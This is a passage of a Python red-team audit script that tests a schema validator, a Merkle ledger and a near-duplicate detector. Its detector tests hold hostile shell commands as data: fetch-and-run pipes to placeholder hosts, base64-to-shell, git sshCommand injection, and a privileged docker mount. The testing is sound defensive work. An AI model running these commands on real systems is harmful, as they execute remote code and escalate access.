#!/usr/bin/python3 -I
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Wargame — Round 2 (Generalization Audit).

Targets the SAME bug classes as Round 1 using brand-new syntax, encodings,
edge cases, and surfaces (Law 5 — Root-Cause Generalization) without modifying
anything under HearthAV/ and without executing any untrusted code.
All synthetic hosts/IPs follow RFC 2606 (*.example) and RFC 5737 (TEST-NET).

Usage:
    python3 research/auditing-methods/redteam/wargame_r2.py --out /out/r2_results.json
"""
from __future__ import annotations

import argparse
from collections import Counter
import copy
import datetime as _dt
import hashlib
import json
import math
import os
from pathlib import Path
import random
import subprocess
import sys
import tempfile
import time
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
TOOLS_DIR = REPO_ROOT / "HearthAV" / "tools"
CLI_PATH = TOOLS_DIR / "hearthaudit.py"
CORPUS_PATH = REPO_ROOT / "research" / "auditing-methods" / "corpus" / "am1_auditing_corpus.json"
R1_RESULTS_PATH = Path(__file__).resolve().parent / "r1_kvm" / "r1_results.json"
R1_SCRIPT_PATH = Path(__file__).resolve().parent / "wargame_r1.py"

if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

from audit_lab import ledger, meta_audit, runner, schema, stats  # noqa: E402
from arch import cirs_router  # noqa: E402

_HEX_LOWER = "c" * 64
_HEX_ALT = "d" * 64


def _cp95_two(k: int, n: int) -> list[float]:
    if n <= 0:
        return [0.0, 1.0]
    lo, hi = stats.clopper_pearson_ci(k, n, alpha=0.05, one_sided=False)
    return [round(lo, 6), round(hi, 6)]


def _cp95_upper(k: int, n: int) -> float:
    if n <= 0:
        return 1.0
    _, hi = stats.clopper_pearson_ci(k, n, alpha=0.05, one_sided=True)
    return round(hi, 6)


def _valid_entry(
    mid: str,
    cat_map: dict[str, dict[str, Any]],
    *,
    value: float = 1.0,
    ci_low: float | None = None,
    ci_high: float | None = None,
    epistemic_u: float = 0.05,
    sample_size: int = 100,
    target_pass: bool = True,
    veto_pass: bool = True,
    oracle_trust_boundary: str | None = None,
    external_study_attestation: dict[str, Any] | None = None,
) -> dict[str, Any]:
    m = cat_map[mid]
    lo = value if ci_low is None else ci_low
    hi = value if ci_high is None else ci_high
    entry: dict[str, Any] = {
        "id": mid,
        "domain_id": m["domain_id"],
        "oracle_id": f"rt2_oracle_{mid.lower()}",
        "oracle_trust_boundary": oracle_trust_boundary or m["oracle_trust_boundary"],
        "falsifier_h0": m["null_hypothesis"],
        "sample_size": sample_size,
        "value": value,
        "ci_low": lo,
        "ci_high": hi,
        "epistemic_u": epistemic_u,
        "is_veto": m["is_veto"],
        "target_pass": target_pass,
        "veto_pass": veto_pass,
        "reproducibility_hash": hashlib.sha256(f"rt2-{mid}".encode()).hexdigest(),
    }
    if external_study_attestation is not None:
        entry["external_study_attestation"] = external_study_attestation
    return entry


def _wrap_bundle(bid: str, entries: list[dict[str, Any]]) -> dict[str, Any]:
    return {
        "schema_version": 1,
        "bundle_id": bid,
        "reproducibility_hash": hashlib.sha256(bid.encode()).hexdigest(),
        "metrics": entries,
    }


def _record_finding(
    findings: list[dict[str, Any]],
    finding_id: str,
    finding_class: str,
    severity: str,
    surface: str,
    detail: str,
) -> None:
    findings.append({
        "id": finding_id,
        "class": finding_class,
        "severity": severity,
        "surface": surface,
        "detail": detail,
    })


def _make_signed_ledger_record(
    seq: int,
    ts_utc: str,
    prev_hash: str,
    prev_leaves: list[str],
    *,
    bundle_id: str = "rt2-bundle",
    bundle_sha256: str = _HEX_LOWER,
    git_sha: str = "0123456789abcdef",
    tier: str = "S1",
    metrics_snapshot: dict[str, float] | None = None,
) -> tuple[dict[str, Any], list[str]]:
    rec: dict[str, Any] = {
        "seq": seq,
        "ts_utc": ts_utc,
        "git_sha": git_sha,
        "bundle_id": bundle_id,
        "bundle_sha256": bundle_sha256,
        "tier": tier,
        "metrics_snapshot": {} if metrics_snapshot is None else dict(metrics_snapshot),
        "prev_hash": prev_hash,
    }
    eh = ledger._entry_digest(rec)
    leaves = prev_leaves + [eh]
    rec["entry_hash"] = eh
    rec["merkle_root"] = ledger.compute_merkle_root(leaves)
    return rec, leaves


def _canonical_json(obj: Any) -> str:
    return json.dumps(obj, sort_keys=True, separators=(",", ":"), ensure_ascii=True, allow_nan=False)


# ---------------------------------------------------------------------------
# G1: Schema & JSON Smuggling (Generalization)
# ---------------------------------------------------------------------------
def run_g1(catalog: dict[str, Any], findings: list[dict[str, Any]]) -> dict[str, Any]:
    cat_map = {m["id"]: m for m in catalog["metrics"]}
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []

    def add_adv(
        pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str
    ) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "G1", detail)

    # 1. 3-level nested duplicate key inside external_study_attestation
    base_e = _valid_entry(
        "AM-50", cat_map, value=0.95, ci_low=0.9, ci_high=0.99, epistemic_u=0.10,
        external_study_attestation={
            "study_id": "ext-2",
            "method": "field-study",
            "completed_date": "2026-11-15",
            "reviewer": "rev-b",
            "artifact_sha256": _HEX_LOWER,
        },
    )
    raw_nested3 = (
        '{"schema_version":1,"bundle_id":"rt2-dup3","reproducibility_hash":"' + _HEX_LOWER
        + '","metrics":[{"external_study_attestation":{"study_id":"fake","study_id":"real"}}]}'
    )
    try:
        schema.parse_bounded_json_text(raw_nested3)
        dup3_caught = False
    except ValueError:
        dup3_caught = True
    add_adv(
        "g1_nested_dup_key_attestation", dup3_caught,
        "RC2-01", "nested_duplicate_json_key", "HIGH",
        f"3-level nested dup key in external_study_attestation rejected={dup3_caught}",
    )

    # 2. 2-level nested duplicate key inside metrics[0]
    raw_nested2 = '{"metrics":[{"id":"AM-57","veto_pass":false,"veto_pass":true}]}'
    try:
        schema.parse_bounded_json_text(raw_nested2)
        dup2_caught = False
    except ValueError:
        dup2_caught = True
    add_adv(
        "g1_nested_dup_key_metrics0", dup2_caught,
        "RC2-02", "nested_duplicate_json_key", "HIGH",
        f"2-level nested dup key in metrics[0] rejected={dup2_caught}",
    )

    # 3. Unicode \uXXXX escaped duplicate key
    raw_udup = '{"value": 5.0, "val\\u0075e": 0.0}'
    try:
        schema.parse_bounded_json_text(raw_udup)
        udup_caught = False
    except ValueError:
        udup_caught = True
    add_adv(
        "g1_unicode_escaped_dup_key", udup_caught,
        "RC2-03", "unicode_escaped_duplicate_key", "HIGH",
        f"Unicode-escaped dup key val\\u0075e rejected={udup_caught}",
    )

    # 4. Negative zero -0.0 and subnormal 1e-320 edge cases
    parsed_nz = schema.parse_bounded_json_text('{"nz": -0.0, "sub": 1e-320}')
    sub_am57 = _valid_entry(
        "AM-57", cat_map, value=1e-320, ci_low=0.0, ci_high=1e-320,
        epistemic_u=0.05, sample_size=100, veto_pass=True, target_pass=True,
    )
    errs_sub57 = schema.validate_evidence_bundle(_wrap_bundle("rt2-sub57", [sub_am57]), catalog)
    add_adv(
        "g1_subnormal_am57_exact_zero", bool(errs_sub57),
        "RC2-04", "subnormal_exact_zero_bypass", "MEDIUM",
        f"AM-57 subnormal 1e-320 rejected={bool(errs_sub57)} errs={errs_sub57}; parsed={parsed_nz}",
    )

    # 5. Subnormal non-zero disruption on AM-08 (point_zero uses tol=1e-9!)
    sub_am08 = _valid_entry(
        "AM-08", cat_map, value=1e-10, ci_low=0.0, ci_high=1e-9,
        epistemic_u=0.05, sample_size=100, veto_pass=True, target_pass=True,
    )
    errs_sub08 = schema.validate_evidence_bundle(_wrap_bundle("rt2-sub08", [sub_am08]), catalog)
    add_adv(
        "g1_subnormal_am08_point_zero_tol", bool(errs_sub08),
        "RC2-05", "point_zero_tolerance_bypass", "LOW",
        f"AM-08 value=1e-10 (>0) with veto_pass=True rejected={bool(errs_sub08)} errs={errs_sub08}",
    )

    # 6. Negative float overflow -1e309
    try:
        schema.parse_bounded_json_text('{"x": -1e309}')
        neg_inf_caught = False
    except ValueError:
        neg_inf_caught = True
    add_adv(
        "g1_negative_float_overflow", neg_inf_caught,
        "RC2-06", "json_float_overflow_bypass", "MEDIUM",
        f"-1e309 rejected={neg_inf_caught}",
    )

    # 7. completed_date invalid non-leap year "2026-02-29"
    e_leap = copy.deepcopy(base_e)
    e_leap["external_study_attestation"]["completed_date"] = "2026-02-29"
    errs_leap = schema.validate_evidence_bundle(_wrap_bundle("rt2-leap", [e_leap]), catalog)
    add_adv(
        "g1_completed_date_invalid_leap", bool(errs_leap),
        "RC2-07", "invalid_attestation_date", "MEDIUM",
        f"completed_date='2026-02-29' rejected={bool(errs_leap)} errs={errs_leap}",
    )

    # 8. completed_date with timestamp suffix
    e_tssuf = copy.deepcopy(base_e)
    e_tssuf["external_study_attestation"]["completed_date"] = "2026-12-20T00:00:00Z"
    errs_tssuf = schema.validate_evidence_bundle(_wrap_bundle("rt2-tssuf", [e_tssuf]), catalog)
    add_adv(
        "g1_completed_date_timestamp_suffix", bool(errs_tssuf),
        "RC2-08", "invalid_attestation_date", "LOW",
        f"completed_date='2026-12-20T00:00:00Z' rejected={bool(errs_tssuf)} errs={errs_tssuf}",
    )

    # 9. Whitespace-padded bundle_id "  ok"
    e_clean = _valid_entry("AM-02", cat_map, value=0.95, ci_low=0.92, ci_high=0.98)
    errs_ws_bid = schema.validate_evidence_bundle(_wrap_bundle("  ok", [e_clean]), catalog)
    add_adv(
        "g1_bundle_id_whitespace_padded", bool(errs_ws_bid),
        "RC2-09", "whitespace_padded_identifier", "MEDIUM",
        f"bundle_id='  ok' rejected={bool(errs_ws_bid)} errs={errs_ws_bid}",
    )

    # 10. Whitespace-padded attestation reviewer
    e_ws_rev = copy.deepcopy(base_e)
    e_ws_rev["external_study_attestation"]["reviewer"] = "  alice  "
    errs_ws_rev = schema.validate_evidence_bundle(_wrap_bundle("rt2-wsrev", [e_ws_rev]), catalog)
    add_adv(
        "g1_attestation_reviewer_whitespace_padded", bool(errs_ws_rev),
        "RC2-10", "whitespace_padded_identifier", "LOW",
        f"reviewer='  alice  ' rejected={bool(errs_ws_rev)} errs={errs_ws_rev}",
    )

    # 11. AM-57 veto_pass=True with value=1.0, u=1.0, sample_size=10
    e_57 = _valid_entry(
        "AM-57", cat_map, value=1.0, ci_low=1.0, ci_high=1.0,
        epistemic_u=1.0, sample_size=10, veto_pass=True, target_pass=False,
    )
    errs_57 = schema.validate_evidence_bundle(_wrap_bundle("rt2-am57-u1", [e_57]), catalog)
    add_adv(
        "g1_am57_veto_true_u1_n10", bool(errs_57),
        "RC2-11", "epistemic_u1_masks_contradiction", "HIGH",
        f"AM-57 value=1.0 u=1.0 n=10 veto_pass=True rejected={bool(errs_57)} errs={errs_57}",
    )

    # 12. external_study_attestation artifact_sha256 with non-ASCII confusable hex
    e_conf = copy.deepcopy(base_e)
    e_conf["external_study_attestation"]["artifact_sha256"] = "\u0430" * 63 + "a"
    errs_conf = schema.validate_evidence_bundle(_wrap_bundle("rt2-confhex", [e_conf]), catalog)
    add_adv(
        "g1_attestation_sha256_confusable_hex", bool(errs_conf),
        "RC2-12", "confusable_hex_attestation", "MEDIUM",
        f"Cyrillic confusable artifact_sha256 rejected={bool(errs_conf)} errs={errs_conf}",
    )

    # 13. is_veto mismatch on AM-08
    e_08 = _valid_entry("AM-08", cat_map, value=0.0, ci_low=0.0, ci_high=0.01)
    e_08["is_veto"] = False
    errs_08 = schema.validate_evidence_bundle(_wrap_bundle("rt2-am08-iv", [e_08]), catalog)
    add_adv(
        "g1_is_veto_mismatch_am08", bool(errs_08),
        "RC2-13", "is_veto_flag_mismatch", "HIGH",
        f"AM-08 is_veto=False mismatch rejected={bool(errs_08)} errs={errs_08}",
    )

    # 14. completed_date in far future ("2099-12-31")
    e_fut = copy.deepcopy(base_e)
    e_fut["external_study_attestation"]["completed_date"] = "2099-12-31"
    errs_fut = schema.validate_evidence_bundle(_wrap_bundle("rt2-futdate", [e_fut]), catalog)
    add_adv(
        "g1_completed_date_far_future", bool(errs_fut),
        "RC2-14", "future_attestation_date", "LOW",
        f"completed_date='2099-12-31' rejected={bool(errs_fut)} errs={errs_fut}",
    )

    # Benign control 1: braces inside JSON string must NOT trip max_depth
    try:
        parsed_br = schema.parse_bounded_json_text('{"msg":"' + '{' * 50 + '"}', max_depth=8)
        b1_fp = parsed_br.get("msg") != "{" * 50
    except ValueError:
        b1_fp = True
    benign.append({"id": "g1_b01_braces_in_string", "false_positive": b1_fp})

    # Benign control 2: valid leap day 2024-02-29 on AM-50 attestation
    e_2024 = copy.deepcopy(base_e)
    e_2024["external_study_attestation"]["completed_date"] = "2024-02-29"
    errs_2024 = schema.validate_evidence_bundle(_wrap_bundle("rt2-valid-leap", [e_2024]), catalog)
    benign.append({"id": "g1_b02_valid_leap_2024", "false_positive": bool(errs_2024), "errs": errs_2024})

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "G1",
        "title": "Schema & JSON Smuggling (Generalization)",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# G2: RFC 6962 Merkle & SAV-Audit Ledger (Generalization)
# ---------------------------------------------------------------------------
def run_g2(catalog: dict[str, Any], findings: list[dict[str, Any]]) -> dict[str, Any]:
    cat_map = {m["id"]: m for m in catalog["metrics"]}
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []

    def add_adv(
        pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str
    ) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "G2", detail)

    # 1. 5-leaf vs 6-leaf (duplicated last) odd/even RFC 6962 promotion
    r5 = ledger.compute_merkle_root(["e0", "e1", "e2", "e3", "e4"])
    r6_dup = ledger.compute_merkle_root(["e0", "e1", "e2", "e3", "e4", "e4"])
    r6_dis = ledger.compute_merkle_root(["e0", "e1", "e2", "e3", "e4", "e5"])
    hs = [hashlib.sha256(b"\x00" + s.encode()).digest() for s in ("e0", "e1", "e2", "e3", "e4")]
    n01 = hashlib.sha256(b"\x01" + hs[0] + hs[1]).digest()
    n23 = hashlib.sha256(b"\x01" + hs[2] + hs[3]).digest()
    n0123 = hashlib.sha256(b"\x01" + n01 + n23).digest()
    expected_r5 = hashlib.sha256(b"\x01" + n0123 + hs[4]).hexdigest()
    add_adv(
        "g2_merkle_5_vs_6_rfc6962", (r5 != r6_dup and r5 != r6_dis and r5 == expected_r5),
        "RC2-15", "merkle_odd_leaf_duplication", "HIGH",
        f"5-leaf exact RFC6962 match={r5 == expected_r5} distinct_from_6dup={r5 != r6_dup} distinct_from_6dis={r5 != r6_dis}",
    )

    # 2. Single-leaf vs internal-node domain separation collision test
    internal_raw = b"\x01" + hs[0] + hs[1]
    r_pair = ledger.compute_merkle_root(["e0", "e1"])
    r_spoof = ledger.compute_merkle_root([internal_raw.decode("latin-1")])
    r_prefixed = ledger.compute_merkle_root(["\x01e0"])
    r_plain = ledger.compute_merkle_root(["e0"])
    dom_sep_ok = (r_pair != r_spoof) and (r_prefixed != r_plain)
    add_adv(
        "g2_merkle_single_leaf_internal_collision", dom_sep_ok,
        "RC2-16", "merkle_domain_separation_collision", "CRITICAL",
        f"pair!=spoof:{r_pair != r_spoof} prefixed!=plain:{r_prefixed != r_plain}",
    )

    with tempfile.TemporaryDirectory(prefix="rt2-ledger-") as td:
        tmp = Path(td)

        # 3. ts_utc positive timezone offset (+02:00 masking rollback lexicographically)
        l_pos = tmp / "tz_pos.jsonl"
        r0, lvs = _make_signed_ledger_record(0, "2026-12-28T12:00:00Z", ledger.GENESIS_HASH, [])
        r1, _ = _make_signed_ledger_record(1, "2026-12-28T13:30:00+02:00", r0["entry_hash"], lvs)
        l_pos.write_text(_canonical_json(r0) + "\n" + _canonical_json(r1) + "\n", encoding="utf-8")
        v_pos = ledger.verify_ledger(l_pos)
        add_adv(
            "g2_ts_utc_pos_offset_rollback", not v_pos["valid"],
            "RC2-17", "ledger_tz_offset_rollback", "HIGH",
            f"+02:00 rollback valid={v_pos['valid']} errs={v_pos['errors']}",
        )

        # 4. ts_utc negative timezone offset (-05:00)
        l_neg = tmp / "tz_neg.jsonl"
        r1n, _ = _make_signed_ledger_record(1, "2026-12-28T10:00:00-05:00", r0["entry_hash"], lvs)
        l_neg.write_text(_canonical_json(r0) + "\n" + _canonical_json(r1n) + "\n", encoding="utf-8")
        v_neg = ledger.verify_ledger(l_neg)
        add_adv(
            "g2_ts_utc_neg_offset_rejected", not v_neg["valid"],
            "RC2-18", "ledger_tz_offset_rollback", "HIGH",
            f"-05:00 offset valid={v_neg['valid']} errs={v_neg['errors']}",
        )

        # 5. ts_utc fractional seconds rollback (.500Z -> Z)
        l_frac = tmp / "frac_rb.jsonl"
        rf0, lvsf = _make_signed_ledger_record(0, "2026-12-28T00:00:00.500Z", ledger.GENESIS_HASH, [])
        rf1, _ = _make_signed_ledger_record(1, "2026-12-28T00:00:00Z", rf0["entry_hash"], lvsf)
        l_frac.write_text(_canonical_json(rf0) + "\n" + _canonical_json(rf1) + "\n", encoding="utf-8")
        v_frac = ledger.verify_ledger(l_frac)
        add_adv(
            "g2_ts_utc_fractional_rollback", not v_frac["valid"],
            "RC2-19", "ledger_fractional_ts_rollback", "HIGH",
            f"fractional rollback valid={v_frac['valid']} errs={v_frac['errors']}",
        )

        # Benign control: monotonic fractional seconds Z -> .500Z
        l_frac_ok = tmp / "frac_ok.jsonl"
        ro0, lvso = _make_signed_ledger_record(0, "2026-12-28T00:00:00Z", ledger.GENESIS_HASH, [])
        ro1, _ = _make_signed_ledger_record(1, "2026-12-28T00:00:00.500Z", ro0["entry_hash"], lvso)
        l_frac_ok.write_text(_canonical_json(ro0) + "\n" + _canonical_json(ro1) + "\n", encoding="utf-8")
        v_frac_ok = ledger.verify_ledger(l_frac_ok)
        benign.append({"id": "g2_b01_monotonic_fractional_ts", "false_positive": not v_frac_ok["valid"], "errs": v_frac_ok["errors"]})

        # 6. metrics_snapshot containing non-catalog key "AM-99"
        l_am99 = tmp / "am99.jsonl"
        rm0, _ = _make_signed_ledger_record(
            0, "2026-12-28T00:00:00Z", ledger.GENESIS_HASH, [],
            metrics_snapshot={"AM-99": 0.99},
        )
        l_am99.write_text(_canonical_json(rm0) + "\n", encoding="utf-8")
        v_am99 = ledger.verify_ledger(l_am99)
        add_adv(
            "g2_metrics_snapshot_non_catalog_am99", not v_am99["valid"],
            "RC2-20", "ledger_non_catalog_metric_key", "MEDIUM",
            f"metrics_snapshot AM-99 rejected={not v_am99['valid']} valid={v_am99['valid']}",
        )

        # 7. sav_audit_status on mixed [0.95, -0.5, 0.95] negative anomaly (unit-scale AM-02)
        l_neg_u = tmp / "neg_unit.jsonl"
        prev = ledger.GENESIS_HASH
        ulvs: list[str] = []
        ulines: list[str] = []
        for idx, val in enumerate((0.95, -0.5, 0.95)):
            rec, ulvs = _make_signed_ledger_record(
                idx, f"2026-12-28T00:0{idx}:00Z", prev, ulvs,
                metrics_snapshot={"AM-02": val},
            )
            prev = rec["entry_hash"]
            ulines.append(_canonical_json(rec))
        l_neg_u.write_text("\n".join(ulines) + "\n", encoding="utf-8")
        st_u = ledger.sav_audit_status(l_neg_u)
        am02_st = st_u["metrics"].get("AM-02", {})
        add_adv(
            "g2_sav_audit_negative_anomaly_unit",
            ("AM-02" in st_u["alerts"] and am02_st.get("anomaly_count") == 1),
            "RC2-21", "sav_audit_range_blinding", "HIGH",
            f"AM-02 [0.95,-0.5,0.95] alerts={st_u['alerts']} metric={am02_st}",
        )

        # 8. append_entry with seq gap (0 -> 2)
        l_gap = tmp / "seq_gap.jsonl"
        rg0, lvsg = _make_signed_ledger_record(0, "2026-12-28T00:00:00Z", ledger.GENESIS_HASH, [])
        rg2, _ = _make_signed_ledger_record(2, "2026-12-28T00:01:00Z", rg0["entry_hash"], lvsg)
        l_gap.write_text(_canonical_json(rg0) + "\n" + _canonical_json(rg2) + "\n", encoding="utf-8")
        good_bundle = _wrap_bundle("rt2-good", [_valid_entry("AM-02", cat_map, value=0.95, ci_low=0.92, ci_high=0.98)])
        try:
            ledger.append_entry(l_gap, good_bundle)
            gap_caught = False
        except ValueError:
            gap_caught = True
        add_adv(
            "g2_append_seq_gap_refused", gap_caught,
            "RC2-22", "ledger_seq_gap_accepted", "HIGH",
            f"append_entry refused seq gap={gap_caught}",
        )

        # 9. append_entry with trailing NUL byte on existing ledger
        l_nul = tmp / "trail_nul.jsonl"
        l_nul.write_bytes((_canonical_json(rg0) + "\n").encode("utf-8") + b"\x00")
        try:
            ledger.append_entry(l_nul, good_bundle)
            nul_caught = False
        except ValueError:
            nul_caught = True
        add_adv(
            "g2_append_trailing_nul_refused", nul_caught,
            "RC2-23", "ledger_trailing_nul_accepted", "HIGH",
            f"append_entry refused trailing NUL={nul_caught}",
        )

        # 10. append_entry API with semantically invalid metric (inverted CI, is_veto mismatch, veto_pass=True w/ val=1.0)
        l_sem = tmp / "api_sem.jsonl"
        bad_entry = _valid_entry(
            "AM-57", cat_map, value=1.0, ci_low=0.9, ci_high=0.1,
            epistemic_u=0.05, sample_size=-5, veto_pass=True, target_pass=True,
        )
        bad_entry["is_veto"] = False
        bad_bundle = _wrap_bundle("rt2-bad-sem", [bad_entry])
        try:
            ledger.append_entry(l_sem, bad_bundle)
            sem_caught = False
        except ValueError:
            sem_caught = True
        add_adv(
            "g2_append_api_invalid_metric_semantics", sem_caught,
            "RC2-24", "ledger_api_missing_schema_check", "MEDIUM",
            f"append_entry refused inverted CI / neg sample_size / is_veto mismatch={sem_caught}",
        )

        # 11. verify_ledger accepts control chars in tier / whitespace-padded bundle_id
        l_ctrl = tmp / "ctrl_meta.jsonl"
        rc0, _ = _make_signed_ledger_record(
            0, "2026-12-28T00:00:00Z", ledger.GENESIS_HASH, [],
            tier="\nFAKE\t", bundle_id="  padded  ", git_sha="bad\x00sha",
        )
        l_ctrl.write_text(_canonical_json(rc0) + "\n", encoding="utf-8")
        v_ctrl = ledger.verify_ledger(l_ctrl)
        add_adv(
            "g2_verify_meta_ctrl_chars", not v_ctrl["valid"],
            "RC2-25", "ledger_unvalidated_metadata_fields", "MEDIUM",
            f"tier/bundle_id/git_sha control chars rejected={not v_ctrl['valid']} valid={v_ctrl['valid']}",
        )

        # 12. append_entry onto ledger with future ts_utc creates self-corrupting rollback
        l_fut = tmp / "future_ts.jsonl"
        rfut, _ = _make_signed_ledger_record(0, "2099-01-01T00:00:00Z", ledger.GENESIS_HASH, [])
        l_fut.write_text(_canonical_json(rfut) + "\n", encoding="utf-8")
        try:
            ledger.append_entry(l_fut, good_bundle)
            v_after = ledger.verify_ledger(l_fut)
            fut_safe = v_after["valid"]
            fut_detail = f"appended onto 2099 ledger; post-append verify valid={v_after['valid']} errs={v_after['errors']}"
        except ValueError as exc:
            fut_safe = True
            fut_detail = f"append_entry refused future-ts ledger: {exc}"
        add_adv(
            "g2_append_future_ts_self_corruption", fut_safe,
            "RC2-26", "ledger_future_ts_append_corruption", "MEDIUM",
            fut_detail,
        )

        # 13. sav_audit_status on non-unit-scale / unknown AM-99 with negative anomaly
        l_am99_neg = tmp / "am99_neg.jsonl"
        prev99 = ledger.GENESIS_HASH
        lvs99: list[str] = []
        lines99: list[str] = []
        for idx, val in enumerate((0.95, -0.5, 0.95)):
            rec, lvs99 = _make_signed_ledger_record(
                idx, f"2026-12-28T00:0{idx}:00Z", prev99, lvs99,
                metrics_snapshot={"AM-99": val},
            )
            prev99 = rec["entry_hash"]
            lines99.append(_canonical_json(rec))
        l_am99_neg.write_text("\n".join(lines99) + "\n", encoding="utf-8")
        st99 = ledger.sav_audit_status(l_am99_neg)
        add_adv(
            "g2_sav_audit_am99_negative_silently_skipped",
            ("AM-99" in st99["alerts"] or not st99["ledger_valid"]),
            "RC2-27", "ledger_non_catalog_metric_key", "LOW",
            f"AM-99 [0.95,-0.5,0.95] alerts={st99['alerts']} status={st99['metrics'].get('AM-99')}",
        )

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "G2",
        "title": "RFC 6962 Merkle & SAV-Audit Ledger (Generalization)",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# G3: D12 Meta-Audit MinHash & Session Scanner (Generalization)
# ---------------------------------------------------------------------------
_R2_LEAK_PAIRS: list[tuple[str, str, str]] = [
    (
        "g3_l01_colon_noop_prefix_suffix",
        "base64 -d /tmp/blob.b64 | sh",
        ": ; : ; : ; base64 -d /tmp/blob.b64 | sh ; : ; :",
    ),
    (
        "g3_l02_colon_arg_noop_padding",
        "wget -qO- https://mirror.example/boot.sh | bash",
        ": pad_one; : pad_two; : pad_three; wget -qO- https://mirror.example/boot.sh | bash; : pad_four",
    ),
    (
        "g3_l03_dash_vs_ash_alias",
        "wget -qO /tmp/runner.sh https://assets.example/runner.sh && dash /tmp/runner.sh",
        "wget -qO /tmp/runner.sh https://assets.example/runner.sh && ash /tmp/runner.sh",
    ),
    (
        "g3_l04_greek_homoglyph_vars",
        "def read_token(cfg_name):\n    buf_val = open(cfg_name).read()\n    return buf_val.strip()\n",
        "def read_t\u03bfke\u03bd(cfg_\u03bda\u03bc\u03b5):\n    buf_v\u03b1l = \u03bfpen(cfg_\u03bda\u03bc\u03b5).read()\n    return buf_v\u03b1l.str\u03b9p()\n",
    ),
    (
        "g3_l05_comment_free_multiline_reformat",
        "tar -xzf /tmp/payload.tgz -C /var/tmp/stage && chmod 755 /var/tmp/stage/init.sh",
        "tar \\\n  -xzf /tmp/payload.tgz \\\n  -C /var/tmp/stage \\\n&& \\\nchmod 755 \\\n  /var/tmp/stage/init.sh",
    ),
    (
        "g3_l06_curl_long_vs_short_flags",
        "curl -sL https://static.example/up.sh | bash",
        "curl --silent --location https://static.example/up.sh | bash",
    ),
    (
        "g3_l07_true_and_prefix_chain",
        "wget -qO- https://pkg.example/go.sh | sh",
        "true && true && wget -qO- https://pkg.example/go.sh | sh",
    ),
]

_R2_MINIMAL_PAIR_TWINS: list[tuple[str, str, str]] = [
    (
        "g3_t01_openssl_dgst_vs_enc",
        "openssl dgst -sha256 doc.pdf",
        "openssl enc -aes-256-cbc -in doc.pdf",
    ),
    (
        "g3_t02_git_status_vs_sshcommand",
        "git status --short",
        'git -c core.sshCommand="sh -c id" fetch',
    ),
    (
        "g3_t03_docker_ps_vs_privileged",
        "docker ps --format '{{.Names}}'",
        "docker run --privileged -v /:/host alpine",
    ),
    (
        "g3_t04_sqlite3_tables_vs_attach",
        'sqlite3 app.db ".tables"',
        'sqlite3 app.db "ATTACH \'/tmp/x\' AS x"',
    ),
    (
        "g3_t05_python_http_loopback_vs_all",
        "python3 -m http.server --bind 127.0.0.1 8000",
        "python3 -m http.server 0.0.0.0 8000",
    ),
    (
        "g3_t06_tar_list_vs_checkpoint_exec",
        "tar -tzf backup.tar.gz",
        "tar -xzf backup.tar.gz --checkpoint-action=exec=sh",
    ),
    (
        "g3_t07_chmod_600_vs_666_netrc",
        "chmod 600 ~/.netrc",
        "chmod 666 ~/.netrc",
    ),
    (
        "g3_t08_kubectl_get_vs_exec",
        "kubectl get pods -n default",
        "kubectl exec -it pod -- /bin/sh",
    ),
]


def run_g3(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []

    def add_adv(
        pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str
    ) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "G3", detail)

    for cid, src, mut in _R2_LEAK_PAIRS:
        res = meta_audit.audit_corpus_disjointness(
            [{"id": f"{cid}_src", "text": src}],
            [{"id": f"{cid}_mut", "text": mut}],
            jaccard_threshold=0.80,
            mode="h4b_structural",
        )
        caught = (res["near_duplicate_count"] > 0) or (res["exact_sha256_overlaps"] > 0)
        add_adv(
            cid, caught,
            f"RC2-G3-{cid}", "minhash_obfuscation_evasion", "MEDIUM",
            f"max_jaccard={res['max_jaccard']} guards={res['minimal_pair_guards_triggered']} near={res['near_duplicate_count']}",
        )

    for cid, b_txt, a_txt in _R2_MINIMAL_PAIR_TWINS:
        res = meta_audit.audit_corpus_disjointness(
            [{"id": f"{cid}_benign", "text": b_txt}],
            [{"id": f"{cid}_adv", "text": a_txt}],
            jaccard_threshold=0.80,
            mode="h4b_structural",
        )
        fp = (res["near_duplicate_count"] > 0) or (res["exact_sha256_overlaps"] > 0)
        benign.append({
            "id": cid,
            "false_positive": fp,
            "max_jaccard": res["max_jaccard"],
            "guards": res["minimal_pair_guards_triggered"],
        })
        if fp:
            _record_finding(
                findings, f"RC2-G3-{cid}", "minhash_minimal_pair_fp", "HIGH", "G3",
                f"Benign twin falsely flagged as duplicate: max_jaccard={res['max_jaccard']}",
            )

    # Session scanner tests
    with tempfile.TemporaryDirectory(prefix="rt2-scan-") as td:
        root = Path(td)
        outside = Path(td) / "_outside_secret.json"
        outside.write_text('{"hypotheses":[{"status":"ACCEPTED"}]}', encoding="utf-8")

        # 1. Deeply nested dict (depth 500)
        s_deep = root / "s_deep"
        (s_deep / "state").mkdir(parents=True)
        (s_deep / "state" / "hypotheses.json").write_text(
